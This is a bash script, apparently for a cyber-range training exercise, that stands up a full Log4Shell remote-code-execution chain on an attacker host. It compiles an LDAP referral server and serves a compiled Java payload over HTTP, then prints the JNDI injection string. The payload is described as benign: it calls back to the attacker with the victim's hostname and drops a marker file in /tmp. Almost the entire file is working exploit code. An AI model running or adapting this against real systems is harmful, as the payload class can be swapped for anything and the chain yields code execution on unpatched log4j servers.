#!/usr/bin/env bash
# Log4Shell full-RCE-chain attacker setup (MIST Cyber Range — authorized, isolated training range).
# Stands up a JNDI/LDAP referral server + HTTP payload server on this (attacker) host so a
# vulnerable log4j app that resolves ${jndi:ldap://THIS:1389/Exploit} loads Exploit.class over HTTP
# and runs a BENIGN, tagged callback (proof of code execution). Non-destructive: the payload only
# opens one HTTP GET back to the attacker with a unique token and writes /tmp/log4shell_pwned_<token>.
#
# Usage:  ./setup_attacker.sh <attacker_ip> [ldap_port] [http_port] [token]
#   writes everything under ~/log4shell_attacker/, launches both servers in the background,
#   prints the TOKEN and the JNDI string to use. Re-running kills prior servers first.
set -euo pipefail
ATTACKER_IP="${1:?attacker_ip required}"
LDAP_PORT="${2:-1389}"
HTTP_PORT="${3:-8888}"
TOKEN="${4:-$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')}"
WORK="$HOME/log4shell_attacker"
SDK_VER="6.0.11"
SDK_JAR="unboundid-ldapsdk-${SDK_VER}.jar"
SDK_URL="https://repo1.maven.org/maven2/com/unboundid/unboundid-ldapsdk/${SDK_VER}/${SDK_JAR}"

mkdir -p "$WORK"; cd "$WORK"
# stop any prior servers from a previous run
pkill -f 'LDAPRefServer' 2>/dev/null || true
pkill -f "http.server ${HTTP_PORT}" 2>/dev/null || true
sleep 1

# official UnboundID LDAP SDK (Maven Central) — the only external dependency
[ -f "$SDK_JAR" ] || curl -fsSL -o "$SDK_JAR" "$SDK_URL"

# --- benign payload: pure-Java callback + marker file (no curl dependency in the victim) ---
cat > Exploit.java <<EOF
public class Exploit {
  static { run(); }
  public Exploit() { run(); }
  private static void run() {
    try {
      String t = "${TOKEN}";
      String h = java.net.InetAddress.getLocalHost().getHostName();
      java.net.HttpURLConnection c = (java.net.HttpURLConnection)
        new java.net.URL("http://${ATTACKER_IP}:${HTTP_PORT}/pwned?token=" + t + "&host=" + h).openConnection();
      c.setConnectTimeout(3000); c.setReadTimeout(3000); c.getResponseCode(); c.disconnect();
      java.io.FileOutputStream f = new java.io.FileOutputStream("/tmp/log4shell_pwned_" + t);
      f.write(("pwned " + t + " " + h).getBytes()); f.close();
    } catch (Throwable e) { /* benign: swallow */ }
  }
}
EOF
# compile payload for the victim's (older) JVM
javac --release 8 Exploit.java

# --- LDAP referral server (canonical marshalsec logic, standalone over UnboundID SDK) ---
cat > LDAPRefServer.java <<'EOF'
import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;
import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;
import java.net.InetAddress;
import java.net.URL;

public class LDAPRefServer {
  private static final String LDAP_BASE = "dc=example,dc=com";
  public static void main(String[] args) throws Exception {
    int port = Integer.parseInt(args.length > 1 ? args[1] : "1389");
    String codebase = args.length > 0 ? args[0] : "http://127.0.0.1:8888/#Exploit";
    InMemoryDirectoryServerConfig config = new InMemoryDirectoryServerConfig(LDAP_BASE);
    config.setListenerConfigs(new InMemoryListenerConfig("listen",
      InetAddress.getByName("0.0.0.0"), port,
      ServerSocketFactory.getDefault(), SocketFactory.getDefault(),
      (SSLSocketFactory) SSLSocketFactory.getDefault()));
    config.addInMemoryOperationInterceptor(new Op(new URL(codebase)));
    InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
    System.out.println("LDAP referral server on 0.0.0.0:" + port + " -> " + codebase);
    ds.startListening();
  }
  private static class Op extends InMemoryOperationInterceptor {
    private final URL cb;
    Op(URL cb) { this.cb = cb; }
    public void processSearchResult(InMemoryInterceptedSearchResult result) {
      String base = result.getRequest().getBaseDN();
      Entry e = new Entry(base);
      try {
        String s = cb.toString(); int r = s.indexOf('#');
        String codeBase = r > 0 ? s.substring(0, r) : s;
        String factory = cb.getRef();
        e.addAttribute("javaClassName", "Exploit");
        e.addAttribute("javaCodeBase", codeBase);
        e.addAttribute("objectClass", "javaNamingReference");
        e.addAttribute("javaFactory", factory);
        result.sendSearchEntry(e);
        result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
      } catch (Exception ex) { ex.printStackTrace(); }
    }
  }
}
EOF
javac --release 11 -cp "$SDK_JAR" LDAPRefServer.java   # match Kali's java 11 runtime (javac defaults to 21)

# --- launch both servers in the background ---
nohup python3 -m http.server "$HTTP_PORT" >"$WORK/http.log" 2>&1 &
nohup java -cp "$SDK_JAR:." LDAPRefServer "http://${ATTACKER_IP}:${HTTP_PORT}/#Exploit" "$LDAP_PORT" >"$WORK/ldap.log" 2>&1 &
sleep 2

echo "TOKEN=${TOKEN}"
echo "JNDI=\${jndi:ldap://${ATTACKER_IP}:${LDAP_PORT}/Exploit}"
echo "http.server: $(pgrep -f "http.server ${HTTP_PORT}" >/dev/null && echo UP || echo DOWN)  port ${HTTP_PORT}"
echo "LDAPRefServer: $(pgrep -f LDAPRefServer >/dev/null && echo UP || echo DOWN)  port ${LDAP_PORT}"
echo "workdir: ${WORK}"
